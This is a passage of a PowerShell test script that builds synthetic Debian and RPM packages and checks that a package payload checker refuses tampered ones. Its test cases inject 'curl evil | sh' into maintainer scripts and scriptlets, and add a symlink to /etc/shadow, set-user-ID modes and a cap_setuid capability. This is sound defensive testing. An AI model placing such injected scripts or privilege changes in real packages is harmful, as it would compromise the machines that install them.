#Requires -Version 7.3
<#
.SYNOPSIS
    Tests setup/Linux/PayloadCheck.psm1 with synthetic packages: no Linux builder needed.
.DESCRIPTION
    Builds a small stage, then a .deb and an .rpm of it the way pack.sh lays them out (tar entries written with .NET's
    TarWriter, compressed and wrapped with bsdtar; the rpm lead and headers written here), and checks that the
    unchanged packages pass and that each kind of change a builder could make is refused: a changed or added file, a
    changed mode, owner or set-user-ID bit, a link, a changed maintainer script or scriptlet, an owner other than root
    in the .deb's control archive, an extra rpm trigger script, and an rpm header that does not describe its payload.
    The installer bundle (New-KgInstallerBundle) is checked for the licence checker (bin/keysgateway-license-check,
    0755, in SHA256SUMS) and for denied files.
    Needs bsdtar (tar.exe on Windows, libarchive-tools elsewhere, or the one KEYSGATEWAY_BSDTAR names). The real
    packages are checked by every -Packages linux build.
#>
[CmdletBinding()]
param()
Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

Import-Module (Join-Path $PSScriptRoot '..' 'Common' 'KgBuild.psm1') -Force
Import-Module (Join-Path $PSScriptRoot '..' 'Linux' 'PayloadCheck.psm1') -Force
$packRoot = Join-Path $PSScriptRoot '..' 'Linux' 'pack'

$script:failures = [System.Collections.Generic.List[string]]::new()
function Check([string] $Name, [bool] $Condition, [string] $Detail = '') {
    if ($Condition) { Write-Host "  ok   $Name" } else { Write-Host "  FAIL $Name $Detail"; $script:failures.Add($Name) }
}

$tar = Get-KgBsdTar
$version = '1.2.3'
$guideUrl = "https://github.com/Allied-Bits-Ltd/KeysGateway/tree/v$version/docs/guide"
$work = Join-Path ([System.IO.Path]::GetTempPath()) ('kg-payload-test-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $work | Out-Null

function New-File([string] $Path, [string] $Text) {
    New-Item -ItemType Directory -Path (Split-Path -Parent $Path) -Force | Out-Null
    [System.IO.File]::WriteAllText($Path, $Text, [System.Text.UTF8Encoding]::new($false))
}

# Entries: Path (no leading ./), Type (Directory, File, Link), Mode, Uid, Data (bytes), Target.
function Get-PackageEntries {
    param([string] $Stage, [string] $Messages, [switch] $Deb)
    $entries = [System.Collections.Generic.List[object]]::new()
    $add = { param($p, $t, $m, $d) $entries.Add([pscustomobject]@{ Path = $p; Type = $t; Mode = $m; Uid = 0; Data = $d; Target = $null }) }
    foreach ($dir in 'opt', 'opt/keysgateway', 'usr', 'usr/bin', 'usr/lib', 'usr/lib/systemd', 'usr/lib/systemd/system', 'usr/share',
        'usr/share/doc', 'usr/share/doc/keysgateway', 'usr/share/doc/keysgateway/guide', 'usr/share/keysgateway', 'usr/share/keysgateway/messages',
        'usr/share/icons', 'usr/share/icons/hicolor') {
        & $add $dir 'Directory' 0x1ED $null
    }
    foreach ($icon in Get-KgLinuxIcons) {
        # usr/share/icons/hicolor/<size>/apps and its parent
        $apps = $icon.Target.Substring(0, $icon.Target.LastIndexOf('/'))
        foreach ($dir in $apps.Substring(0, $apps.LastIndexOf('/')), $apps) { & $add $dir 'Directory' 0x1ED $null }
        & $add $icon.Target 'File' 0x1A4 ([System.IO.File]::ReadAllBytes($icon.Source))
    }
    foreach ($file in Get-ChildItem -LiteralPath $Stage -Recurse -File) {
        $relative = [System.IO.Path]::GetRelativePath($Stage, $file.FullName).Replace('\', '/')
        if ($relative -eq 'build-manifest.env') { continue }
        $target = if ($relative -in 'LICENSE.md', 'LICENSE-Commercial-Internal-Server.md', 'LICENSE-Commercial-Public-Server.md', 'THIRD-PARTY-NOTICES.md', 'appsettings.example.json') { "usr/share/doc/keysgateway/$relative" }
        elseif ($relative.StartsWith('docs/')) { 'usr/share/doc/keysgateway/guide/' + $relative.Substring(5) }
        else { "opt/keysgateway/$relative" }
        $mode = if ($relative -in 'KeysGateway.Server', 'createdump') { 0x1ED } else { 0x1A4 }
        & $add $target 'File' $mode ([System.IO.File]::ReadAllBytes($file.FullName))
    }
    & $add 'usr/lib/systemd/system/keysgateway.service' 'File' 0x1A4 ([System.IO.File]::ReadAllBytes((Join-Path $packRoot 'keysgateway.service')))
    & $add 'usr/bin/keysgateway' 'File' 0x1ED ([System.IO.File]::ReadAllBytes((Join-Path $packRoot 'keysgateway')))
    foreach ($m in Get-ChildItem -LiteralPath $Messages -File) { & $add "usr/share/keysgateway/messages/$($m.Name)" 'File' 0x1A4 ([System.IO.File]::ReadAllBytes($m.FullName)) }
    & $add 'usr/share/doc/keysgateway/copyright' 'File' 0x1A4 ([System.Text.Encoding]::UTF8.GetBytes("KeysGateway`n"))
    if ($Deb) { & $add 'usr/share/doc/keysgateway/changelog.Debian.gz' 'File' 0x1A4 ([byte[]] @(0x1F, 0x8B, 8, 0)) }
    return $entries
}

function Write-Tar([string] $Path, $Entries, [string] $Prefix) {
    $stream = [System.IO.File]::Create($Path)
    try {
        $writer = [System.Formats.Tar.TarWriter]::new($stream, [System.Formats.Tar.TarEntryFormat]::Pax, $false)
        foreach ($e in $Entries) {
            $type = switch ($e.Type) { 'Directory' { 'Directory' } 'Link' { 'SymbolicLink' } default { 'RegularFile' } }
            $entry = [System.Formats.Tar.PaxTarEntry]::new([System.Formats.Tar.TarEntryType] $type, $Prefix + $e.Path)
            $entry.Mode = [System.IO.UnixFileMode] $e.Mode
            $entry.Uid = $e.Uid; $entry.Gid = 0; $entry.UserName = if ($e.Uid -eq 0) { 'root' } else { 'other' }; $entry.GroupName = 'root'
            if ($e.PSObject.Properties['UserName']) { $entry.UserName = $e.UserName }
            if ($e.PSObject.Properties['GroupName']) { $entry.GroupName = $e.GroupName }
            if ($e.Type -eq 'Link') { $entry.LinkName = $e.Target }
            if ($e.Type -eq 'File') { $entry.DataStream = [System.IO.MemoryStream]::new([byte[]] $e.Data) }
            $writer.WriteEntry($entry)
        }
        $writer.Dispose()
    }
    finally { $stream.Dispose() }
}

function Write-Ar([string] $Path, $Members) {
    # An ar archive of the given members (name, file) in this order, as dpkg-deb writes it.
    $out = [System.IO.File]::Create($Path)
    try {
        $magic = [System.Text.Encoding]::ASCII.GetBytes("!<arch>`n")
        $out.Write($magic, 0, $magic.Length)
        foreach ($m in $Members) {
            $bytes = [System.IO.File]::ReadAllBytes($m[1])
            $header = '{0,-16}{1,-12}{2,-6}{3,-6}{4,-8}{5,-10}' -f $m[0], '0', '0', '0', '100644', $bytes.Length
            $header = [System.Text.Encoding]::ASCII.GetBytes($header + "```n")
            $out.Write($header, 0, $header.Length)
            $out.Write($bytes, 0, $bytes.Length)
            if ($bytes.Length % 2 -eq 1) { $out.WriteByte(0x0A) }
        }
    }
    finally { $out.Dispose() }
}

function New-Deb([string] $Path, $Entries, [hashtable] $ControlOverride = @{}, [scriptblock] $Members, [scriptblock] $ControlChange) {
    $dir = Join-Path $work ('deb-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $control = [System.IO.File]::ReadAllText((Join-Path $packRoot 'deb' 'control.in')).Replace('@VERSION@', "$version-1").Replace('@ARCH@', 'amd64').
        Replace('@INSTALLED_SIZE@', '1234').Replace('@MAINTAINER@', 'Test <test@example.com>').Replace('@GUIDE_URL@', $guideUrl)
    $controlEntries = [System.Collections.Generic.List[object]]::new()
    $controlEntries.Add([pscustomobject]@{ Path = ''; Type = 'Directory'; Mode = 0x1ED; Uid = 0; Data = $null; Target = $null })
    $controlEntries.Add([pscustomobject]@{ Path = 'control'; Type = 'File'; Mode = 0x1A4; Uid = 0; Data = [System.Text.Encoding]::UTF8.GetBytes($control); Target = $null })
    $controlEntries.Add([pscustomobject]@{ Path = 'md5sums'; Type = 'File'; Mode = 0x1A4; Uid = 0; Data = [byte[]] @(0x0A); Target = $null })
    foreach ($s in 'preinst', 'postinst', 'prerm', 'postrm') {
        $data = if ($ControlOverride.ContainsKey($s)) { [System.Text.Encoding]::UTF8.GetBytes($ControlOverride[$s]) } else { [System.IO.File]::ReadAllBytes((Join-Path $packRoot 'deb' $s)) }
        $controlEntries.Add([pscustomobject]@{ Path = $s; Type = 'File'; Mode = 0x1ED; Uid = 0; Data = $data; Target = $null })
    }
    if ($ControlChange) { & $ControlChange $controlEntries }
    Write-Tar (Join-Path $dir 'control.tar') $controlEntries './'
    Write-Tar (Join-Path $dir 'data.tar') $Entries './'
    foreach ($name in 'control', 'data') {
        & $tar -c --xz -f (Join-Path $dir "$name.tar.xz") --format pax "@$(Join-Path $dir "$name.tar")"
        if ($LASTEXITCODE -ne 0) { throw "bsdtar failed" }
        Remove-Item -LiteralPath (Join-Path $dir "$name.tar")
    }
    [System.IO.File]::WriteAllText((Join-Path $dir 'debian-binary'), "2.0`n")
    if ($Members) { Write-Ar $Path (& $Members $dir); return }
    Push-Location $dir
    try { & $tar -c --format ar -f $Path debian-binary control.tar.xz data.tar.xz; if ($LASTEXITCODE -ne 0) { throw 'bsdtar ar failed' } }
    finally { Pop-Location }
}

function Get-SpecScript([string] $Name) { return (Get-KgSpecScriptlets)[$Name] }

function New-Rpm([string] $Path, $Entries, [hashtable] $Override = @{}) {
    $dir = Join-Path $work ('rpm-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $files = @($Entries | Where-Object { $_.Path.StartsWith('opt/keysgateway') -or $_.Path -in 'usr/bin/keysgateway', 'usr/lib/systemd/system/keysgateway.service' -or
            $_.Path.StartsWith('usr/share/doc/keysgateway') -or $_.Path.StartsWith('usr/share/keysgateway') -or
            ($_.Path.StartsWith('usr/share/icons/hicolor/') -and $_.Type -eq 'File') })
    Write-Tar (Join-Path $dir 'payload.tar') $files './'
    & $tar -c --format newc --xz -f (Join-Path $dir 'payload.cpio.xz') "@$(Join-Path $dir 'payload.tar')"
    if ($LASTEXITCODE -ne 0) { throw 'bsdtar cpio failed' }
    $tags = [System.Collections.Generic.List[object]]::new()
    $str = { param($t, $v) $tags.Add(@($t, 6, @($v))) }
    $arr = { param($t, $v) $tags.Add(@($t, 8, @($v))) }
    foreach ($pair in @(1023, 'pre'), @(1024, 'post'), @(1025, 'preun'), @(1026, 'postun')) {
        $text = if ($Override.ContainsKey($pair[1])) { $Override[$pair[1]] } else { Get-SpecScript $pair[1] }
        & $str $pair[0] $text
        & $arr ($pair[0] + 62) @('/bin/sh')
    }
    if ($Override.ContainsKey('posttrans')) { & $str 1152 $Override['posttrans'] }
    if ($Override.ContainsKey('obsoletes')) { & $arr 1090 $Override['obsoletes'] }
    if ($Override.ContainsKey('filecaps')) { & $arr 5010 $Override['filecaps'] }
    if ($Override.ContainsKey('provides')) { & $arr 1047 $Override['provides'] }
    if ($Override.ContainsKey('tags')) { foreach ($t in $Override['tags']) { $tags.Add($t) } }
    & $arr 1049 @('glibc', 'libgcc', 'libstdc++', 'openssl-libs', 'zlib', 'shadow-utils', '/bin/sh', 'rpmlib(PayloadFilesHavePrefix)')
    $dirs = [System.Collections.Generic.List[string]]::new()
    $base = @(); $index = @(); $modes = @(); $users = @(); $digests = @()
    foreach ($e in $files) {
        $full = '/' + $e.Path
        $d = $full.Substring(0, $full.LastIndexOf('/') + 1)
        if (-not $dirs.Contains($d)) { $dirs.Add($d) }
        $base += $full.Substring($full.LastIndexOf('/') + 1)
        $index += $dirs.IndexOf($d)
        $typeBits = if ($e.Type -eq 'Directory') { 0x4000 } else { 0x8000 }
        $mode = $typeBits -bor $e.Mode
        if ($Override.ContainsKey('mode') -and $e.Path -eq $Override['mode'][0]) { $mode = $typeBits -bor $Override['mode'][1] }
        $modes += $mode
        $users += 'root'
        $digests += if ($e.Type -eq 'File') { [Convert]::ToHexString([System.Security.Cryptography.SHA256]::HashData([byte[]] $e.Data)).ToLowerInvariant() } else { '' }
    }
    if ($Override.ContainsKey('digest')) { $digests[[array]::IndexOf(@($files.Path), 'opt/keysgateway/KeysGateway.Server')] = '00' * 32 }
    $tags.Add(@(1030, 3, $modes)); $tags.Add(@(1116, 4, $index)); $tags.Add(@(1035, 8, $digests))
    & $arr 1117 $base; & $arr 1118 $dirs.ToArray(); & $arr 1039 $users; & $arr 1040 $users
    $tags.Add(@(5011, 4, @(8)))
    # Header: index entries sorted by tag, store with each value at its natural alignment.
    $store = [System.IO.MemoryStream]::new()
    $index16 = [System.Collections.Generic.List[byte[]]]::new()
    $be = { param([long] $v) [byte[]] @((($v -shr 24) -band 0xFF), (($v -shr 16) -band 0xFF), (($v -shr 8) -band 0xFF), ($v -band 0xFF)) }
    foreach ($t in ($tags | Sort-Object { $_[0] })) {
        $tag, $type, $values = $t
        $align = switch ($type) { 3 { 2 } 4 { 4 } default { 1 } }
        while ($store.Length % $align -ne 0) { $store.WriteByte(0) }
        $offset = $store.Length
        foreach ($v in $values) {
            switch ($type) {
                3 { $store.WriteByte(($v -shr 8) -band 0xFF); $store.WriteByte($v -band 0xFF) }
                4 { $store.Write((& $be $v), 0, 4) }
                default { $b = [System.Text.Encoding]::UTF8.GetBytes([string] $v); $store.Write($b, 0, $b.Length); $store.WriteByte(0) }
            }
        }
        $index16.Add([byte[]] ((& $be $tag) + (& $be $type) + (& $be $offset) + (& $be @($values).Count)))
    }
    $header = [System.IO.MemoryStream]::new()
    $header.Write([byte[]] @(0x8E, 0xAD, 0xE8, 0x01, 0, 0, 0, 0), 0, 8)
    $header.Write((& $be $index16.Count), 0, 4); $header.Write((& $be $store.Length), 0, 4)
    foreach ($i in $index16) { $header.Write($i, 0, 16) }
    $header.Write($store.ToArray(), 0, $store.Length)
    $out = [System.IO.File]::Create($Path)
    try {
        $lead = [byte[]]::new(96); $lead[0] = 0xED; $lead[1] = 0xAB; $lead[2] = 0xEE; $lead[3] = 0xDB; $lead[4] = 3; $lead[79] = 5
        $out.Write($lead, 0, 96)
        $out.Write([byte[]] @(0x8E, 0xAD, 0xE8, 0x01, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0), 0, 16)   # empty signature header
        $out.Write($header.ToArray(), 0, $header.Length)
        $payload = [System.IO.File]::ReadAllBytes((Join-Path $dir 'payload.cpio.xz'))
        $out.Write($payload, 0, $payload.Length)
    }
    finally { $out.Dispose() }
}

function Test-Package([string] $Path) {
    try { Assert-KgPackagePayload -Package $Path -Expected $expected -Version $version -GuideUrl $guideUrl -WorkDir $work 6>$null; return '' }
    catch { return $_.Exception.Message }
}

try {
    Write-Host "PayloadCheck.psm1 tests (bsdtar: $tar)"
    $stage = Join-Path $work 'stage'
    New-File (Join-Path $stage 'KeysGateway.Server') "ELF-binary`n"
    New-File (Join-Path $stage 'createdump') "ELF-createdump`n"
    New-File (Join-Path $stage 'libSystem.Native.so') "so`n"
    New-File (Join-Path $stage 'build-manifest.json') "{}`n"
    New-File (Join-Path $stage 'build-manifest.env') "X=1`n"
    New-File (Join-Path $stage 'LICENSE.md') "license`n"
    New-File (Join-Path $stage 'LICENSE-Commercial-Internal-Server.md') "internal`n"
    New-File (Join-Path $stage 'LICENSE-Commercial-Public-Server.md') "public`n"
    New-File (Join-Path $stage 'THIRD-PARTY-NOTICES.md') "notices`n"
    New-File (Join-Path $stage 'appsettings.example.json') "{}`n"
    New-File (Join-Path $stage 'docs' 'README.md') "guide`n"
    New-File (Join-Path $stage 'docs' 'installation.md') "install`n"
    $messages = Join-Path $work 'messages'
    New-File (Join-Path $messages 'en.msg') "ShX=x`n"
    $expected = Get-KgExpectedPayload -Stage $stage -MessagesDir $messages
    Check 'expected payload: build-manifest.env left out, documents moved' (-not $expected.Files.ContainsKey('opt/keysgateway/build-manifest.env') -and
        $expected.Files.ContainsKey('usr/share/doc/keysgateway/guide/installation.md') -and $expected.Files.ContainsKey('usr/share/doc/keysgateway/LICENSE.md') -and
        $expected.Files.ContainsKey('usr/share/doc/keysgateway/LICENSE-Commercial-Public-Server.md') -and
        -not $expected.Files.ContainsKey('opt/keysgateway/LICENSE-Commercial-Internal-Server.md'))
    $scripts = Get-KgSpecScriptlets
    Check 'spec scriptlets: %pre, %post, %preun and %postun are read' ($scripts['pre'] -match 'useradd' -and $scripts['post'] -match 'setup_dir' -and
        $scripts['preun'] -match 'disable' -and $scripts['postun'] -match 'try-restart' -and $scripts['post'] -notmatch '%preun')

    $good = Get-PackageEntries $stage $messages -Deb
    $deb = Join-Path $work 'keysgateway_1.2.3-1_amd64.deb'
    New-Deb $deb $good
    $result = Test-Package $deb
    Check 'deb: the package made from the stage passes' ($result -eq '') $result

    function Copy-Entries($entries) { return @($entries | ForEach-Object { $_.PSObject.Copy() }) }
    $cases = [ordered]@{
        'a changed binary' = { param($e) ($e | Where-Object Path -eq 'opt/keysgateway/KeysGateway.Server').Data = [System.Text.Encoding]::UTF8.GetBytes("evil`n"); $e }
        'an added file' = { param($e) $e + [pscustomobject]@{ Path = 'opt/keysgateway/evil.so'; Type = 'File'; Mode = 0x1A4; Uid = 0; Data = [byte[]] @(1); Target = $null } }
        'a missing file' = { param($e) @($e | Where-Object Path -ne 'usr/bin/keysgateway') }
        'a set-user-ID binary' = { param($e) ($e | Where-Object Path -eq 'opt/keysgateway/KeysGateway.Server').Mode = 0x9ED; $e }
        'a world-writable file' = { param($e) ($e | Where-Object Path -eq 'opt/keysgateway/libSystem.Native.so').Mode = 0x1B6; $e }
        'a file of another owner' = { param($e) ($e | Where-Object Path -eq 'opt/keysgateway/libSystem.Native.so').Uid = 1000; $e }
        'uid 0 named after the service account' = { param($e) $e | Where-Object Path -eq 'opt/keysgateway/KeysGateway.Server' | Add-Member -NotePropertyName UserName -NotePropertyValue 'keysgateway'; $e }
        'gid 0 named after the service group' = { param($e) $e | Where-Object Path -eq 'opt/keysgateway/KeysGateway.Server' | Add-Member -NotePropertyName GroupName -NotePropertyValue 'keysgateway'; $e }
        'a symbolic link' = { param($e) $e + [pscustomobject]@{ Path = 'opt/keysgateway/link'; Type = 'Link'; Mode = 0x1FF; Uid = 0; Data = $null; Target = '/etc/shadow' } }
        'an unexpected directory' = { param($e) $e + [pscustomobject]@{ Path = 'etc/cron.d'; Type = 'Directory'; Mode = 0x1ED; Uid = 0; Data = $null; Target = $null } }
    }
    foreach ($case in $cases.Keys) {
        $changed = & $cases[$case] (Copy-Entries $good)
        $path = Join-Path $work ('case-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '_amd64.deb')
        New-Deb $path $changed
        $result = Test-Package $path
        Check "deb: $case is refused" ($result -match 'does not match the stage') $result
    }
    # The ar members: exactly debian-binary, control.tar.*, data.tar.*, in this order. A second data member would be
    # read by bsdtar (the last one) but not by dpkg (the first one).
    $evilEntries = & $cases['a changed binary'] (Copy-Entries $good)
    $evilDir = Join-Path $work 'evil-data'
    New-Item -ItemType Directory -Path $evilDir | Out-Null
    $evilDeb = Join-Path $evilDir 'evil_amd64.deb'
    New-Deb $evilDeb $evilEntries
    $evilData = Join-Path $evilDir 'data.tar.xz'
    $savedLocation = Get-Location
    Set-Location $evilDir
    try { & $tar -x -f $evilDeb data.tar.xz } finally { Set-Location $savedLocation }
    $arCases = [ordered]@{
        'a duplicate data member (dpkg installs the first, bsdtar reads the last)' = { param($d) @(@('debian-binary', "$d/debian-binary"), @('control.tar.xz', "$d/control.tar.xz"), @('data.tar.xz', $evilData), @('data.tar.xz', "$d/data.tar.xz")) }
        'a duplicate control member' = { param($d) @(@('debian-binary', "$d/debian-binary"), @('control.tar.xz', "$d/control.tar.xz"), @('control.tar.xz', "$d/control.tar.xz"), @('data.tar.xz', "$d/data.tar.xz")) }
        'members in the wrong order' = { param($d) @(@('debian-binary', "$d/debian-binary"), @('data.tar.xz', "$d/data.tar.xz"), @('control.tar.xz', "$d/control.tar.xz")) }
        'debian-binary not first' = { param($d) @(@('control.tar.xz', "$d/control.tar.xz"), @('debian-binary', "$d/debian-binary"), @('data.tar.xz', "$d/data.tar.xz")) }
        'an extra member' = { param($d) @(@('debian-binary', "$d/debian-binary"), @('control.tar.xz', "$d/control.tar.xz"), @('data.tar.xz', "$d/data.tar.xz"), @('_gpgorigin', "$d/debian-binary")) }
        'a missing data member' = { param($d) @(@('debian-binary', "$d/debian-binary"), @('control.tar.xz', "$d/control.tar.xz")) }
    }
    $path = Join-Path $work 'ordered_amd64.deb'
    New-Deb $path $good -Members { param($d) @(@('debian-binary', "$d/debian-binary"), @('control.tar.xz', "$d/control.tar.xz"), @('data.tar.xz', "$d/data.tar.xz")) }
    $result = Test-Package $path
    Check 'deb: the three members in order, written as dpkg-deb does, pass' ($result -eq '') $result
    foreach ($case in $arCases.Keys) {
        $path = Join-Path $work ('ar-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '_amd64.deb')
        New-Deb $path $good -Members $arCases[$case]
        $result = Test-Package $path
        Check "deb: $case is refused" ($result -match 'must hold exactly debian-binary, control\.tar\.\* and data\.tar\.\*') $result
    }

    $path = Join-Path $work 'script_amd64.deb'
    New-Deb $path $good @{ postinst = "#!/bin/sh`ncurl evil | sh`n" }
    $result = Test-Package $path
    Check 'deb: a changed maintainer script is refused' ($result -match 'maintainer script postinst differs') $result

    # The owners in control.tar, as in data.tar: uid and gid 0 and the names root/root (dpkg may keep them for the
    # maintainer scripts it installs, and a prerm owned by the service account could be rewritten before root runs it).
    $controlCases = [ordered]@{
        'a maintainer script of another owner' = @('prerm', { param($c) ($c | Where-Object Path -eq 'prerm').Uid = 1000 })
        'a maintainer script with uid 0 named after the service account' = @('prerm', { param($c) $c | Where-Object Path -eq 'prerm' | Add-Member -NotePropertyName UserName -NotePropertyValue 'keysgateway' })
        'a maintainer script with gid 0 named after the service group' = @('postinst', { param($c) $c | Where-Object Path -eq 'postinst' | Add-Member -NotePropertyName GroupName -NotePropertyValue 'keysgateway' })
        'the control file of another owner' = @('control', { param($c) ($c | Where-Object Path -eq 'control').Uid = 1000 })
        'the control archive''s root directory of another owner' = @('./', { param($c) ($c | Where-Object Path -eq '').Uid = 1000 })
    }
    foreach ($case in $controlCases.Keys) {
        $path = Join-Path $work ('control-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '_amd64.deb')
        New-Deb $path $good -ControlChange $controlCases[$case][1]
        $result = Test-Package $path
        Check "deb: $case is refused" ($result -match "control entry $([regex]::Escape($controlCases[$case][0])) is owned by [^;]*not root:root") $result
    }

    $goodRpm = Get-PackageEntries $stage $messages
    $rpm = Join-Path $work 'keysgateway-1.2.3-1.x86_64.rpm'
    New-Rpm $rpm $goodRpm
    $result = Test-Package $rpm
    Check 'rpm: the package made from the stage passes' ($result -eq '') $result
    $rpmCases = [ordered]@{
        'a changed %post scriptlet' = @{ post = "curl evil | sh" }
        'a %posttrans script' = @{ posttrans = 'curl evil | sh' }
        'a set-user-ID mode in the header' = @{ mode = @('opt/keysgateway/KeysGateway.Server', 0x9ED) }
        'a header digest that does not match the payload' = @{ digest = $true }
        'an Obsoletes name' = @{ obsoletes = 'openssh-server' }
        'a file capability' = @{ filecaps = 'cap_setuid+ep' }
        'a foreign Provides name' = @{ provides = 'sudo' }
        'a %pretrans program (tag 1153)' = @{ tags = @(, @(1153, 8, @('/usr/bin/lua'))) }
        'a %posttrans program (tag 1154)' = @{ tags = @(, @(1154, 8, @('/usr/bin/lua'))) }
        'a %pretrans script (tag 1151)' = @{ tags = @(, @(1151, 6, @('curl evil | sh'))) }
        'relocation prefixes (tag 1098)' = @{ tags = @(, @(1098, 8, @('/opt'))) }
        'an unknown tag' = @{ tags = @(, @(6000, 6, @('x'))) }
        'scriptlet flags that expand macros at installation' = @{ tags = @(, @(5021, 4, @(1))) }
    }
    foreach ($case in $rpmCases.Keys) {
        $path = Join-Path $work ('case-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '.x86_64.rpm')
        New-Rpm $path $goodRpm $rpmCases[$case]
        $result = Test-Package $path
        Check "rpm: $case is refused" ($result -match 'does not match the stage') $result
    }
    # A tag twice: the check would read one of the values and rpm might apply the other.
    $path = Join-Path $work 'duplicate.x86_64.rpm'
    New-Rpm $path $goodRpm @{ tags = @(, @(1024, 6, @('curl evil | sh'))) }
    $result = Test-Package $path
    Check 'rpm: a header with a tag twice (a second %post) is refused' ($result -match 'tag 1024 twice') $result
    $path = Join-Path $work 'duplicate-files.x86_64.rpm'
    New-Rpm $path $goodRpm @{ tags = @(, @(1030, 3, @(0x81ED))) }
    $result = Test-Package $path
    Check 'rpm: a header with the file modes twice is refused' ($result -match 'tag 1030 twice') $result
    $changed = Copy-Entries $goodRpm
    ($changed | Where-Object Path -eq 'opt/keysgateway/KeysGateway.Server').Data = [System.Text.Encoding]::UTF8.GetBytes("evil`n")
    $path = Join-Path $work 'changed.x86_64.rpm'
    New-Rpm $path $changed
    $result = Test-Package $path
    Check 'rpm: a changed binary is refused' ($result -match 'KeysGateway.Server differs from the stage') $result

    # A denied file (key material, the licence key generator, test signing material) is refused even when the stage
    # holds it too, so that the package matches the stage.
    foreach ($deniedName in 'AlliedBits.LicenseKeyLib.Generation.dll', 'testsigner.pfx', 'license.key', 'signer.p12') {
        $deniedStage = Join-Path $work ('stage-denied-' + [guid]::NewGuid().ToString('N').Substring(0, 6))
        Copy-Item -LiteralPath $stage -Destination $deniedStage -Recurse
        New-File (Join-Path $deniedStage $deniedName) "x`n"
        $savedExpected = $expected
        $expected = Get-KgExpectedPayload -Stage $deniedStage -MessagesDir $messages
        try {
            $path = Join-Path $work ('denied-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '_amd64.deb')
            New-Deb $path (Get-PackageEntries $deniedStage $messages -Deb)
            $result = Test-Package $path
            Check "deb: a denied file ($deniedName) that the stage holds too is refused" ($result -match "opt/keysgateway/$([regex]::Escape($deniedName)) is a denied file") $result
            $path = Join-Path $work ('denied-' + [guid]::NewGuid().ToString('N').Substring(0, 6) + '.x86_64.rpm')
            New-Rpm $path (Get-PackageEntries $deniedStage $messages)
            $result = Test-Package $path
            Check "rpm: a denied file ($deniedName) that the stage holds too is refused" ($result -match "opt/keysgateway/$([regex]::Escape($deniedName)) is a denied file") $result
        }
        finally { $expected = $savedExpected }
    }

    # The installer bundle (New-KgInstallerBundle): the scripts, the packages, the licence checker as
    # bin/keysgateway-license-check (0755, in SHA256SUMS) and no denied file.
    $bundleIn = Join-Path $work 'bundle-in'
    New-Item -ItemType Directory -Path $bundleIn | Out-Null
    $bundlePackages = @('keysgateway_1.2.3-1_amd64.deb', 'keysgateway-1.2.3-1.x86_64.rpm') | ForEach-Object {
        $p = Join-Path $bundleIn $_; New-File $p "package $_`n"; $p
    }
    $checkerBytes = [byte[]] (@(0x7F, 0x45, 0x4C, 0x46, 2, 1, 1, 0) + [System.Text.Encoding]::ASCII.GetBytes('kgtest checker'))
    $fakeChecker = Join-Path $bundleIn 'KeysGateway.LicenseCheck'
    [System.IO.File]::WriteAllBytes($fakeChecker, $checkerBytes)
    $bundleOut = Join-Path $work 'bundle-out'
    New-Item -ItemType Directory -Path $bundleOut | Out-Null
    $bundleName = 'keysgateway-1.2.3-linux-x64-installer'
    $archive = New-KgInstallerBundle -Name $bundleName -Packages $bundlePackages -LicenseCheck $fakeChecker -PackagesDir $bundleOut -WorkDir $work
    $bundleEntries = @{}
    $gzip = [System.IO.Compression.GZipStream]::new([System.IO.File]::OpenRead($archive), [System.IO.Compression.CompressionMode]::Decompress)
    try {
        $reader = [System.Formats.Tar.TarReader]::new($gzip)
        while ($null -ne ($entry = $reader.GetNextEntry())) {
            $data = $null
            if ($entry.DataStream) { $copy = [System.IO.MemoryStream]::new(); $entry.DataStream.CopyTo($copy); $data = $copy.ToArray() }
            $bundleEntries[$entry.Name] = [pscustomobject]@{ Mode = [int] $entry.Mode; Uid = $entry.Uid; Data = $data }
        }
    }
    finally { $gzip.Dispose() }
    $checkerEntry = $bundleEntries["$bundleName/bin/keysgateway-license-check"]
    Check 'bundle: holds bin/keysgateway-license-check' ($null -ne $checkerEntry)
    Check 'bundle: the checker is the given file, 0755, owner root' ($null -ne $checkerEntry -and $checkerEntry.Mode -eq 0x1ED -and $checkerEntry.Uid -eq 0 -and
        [System.Linq.Enumerable]::SequenceEqual([byte[]] $checkerEntry.Data, $checkerBytes))
    Check 'bundle: install.sh and uninstall.sh are 0755' ($bundleEntries["$bundleName/install.sh"].Mode -eq 0x1ED -and $bundleEntries["$bundleName/uninstall.sh"].Mode -eq 0x1ED)
    Check 'bundle: lib/messages.sh and SHA256SUMS are 0644' ($bundleEntries["$bundleName/lib/messages.sh"].Mode -eq 0x1A4 -and $bundleEntries["$bundleName/SHA256SUMS"].Mode -eq 0x1A4)
    Check 'bundle: holds the messages, the license texts and both packages' ($bundleEntries.ContainsKey("$bundleName/messages/en.msg") -and
        $bundleEntries.ContainsKey("$bundleName/licenses/internal.txt") -and $bundleEntries.ContainsKey("$bundleName/keysgateway_1.2.3-1_amd64.deb") -and
        $bundleEntries.ContainsKey("$bundleName/keysgateway-1.2.3-1.x86_64.rpm"))
    $sumsText = [System.Text.Encoding]::UTF8.GetString($bundleEntries["$bundleName/SHA256SUMS"].Data)
    $checkerHash = [Convert]::ToHexString([System.Security.Cryptography.SHA256]::HashData($checkerBytes)).ToLowerInvariant()
    $debHash = (Get-FileHash -LiteralPath $bundlePackages[0] -Algorithm SHA256).Hash.ToLowerInvariant()
    Check 'bundle: SHA256SUMS lists the checker with its hash' ($sumsText -match "(?m)^$checkerHash  bin/keysgateway-license-check$") $sumsText
    Check 'bundle: SHA256SUMS lists the packages' ($sumsText -match "(?m)^$debHash  keysgateway_1\.2\.3-1_amd64\.deb$" -and $sumsText -match 'keysgateway-1\.2\.3-1\.x86_64\.rpm') $sumsText
    $deniedInBundle = @($bundleEntries.Keys | Where-Object { Find-KgDeniedPattern -Name (Split-Path -Leaf $_) })
    Check 'bundle: no denied file' ($deniedInBundle.Count -eq 0) ($deniedInBundle -join ', ')
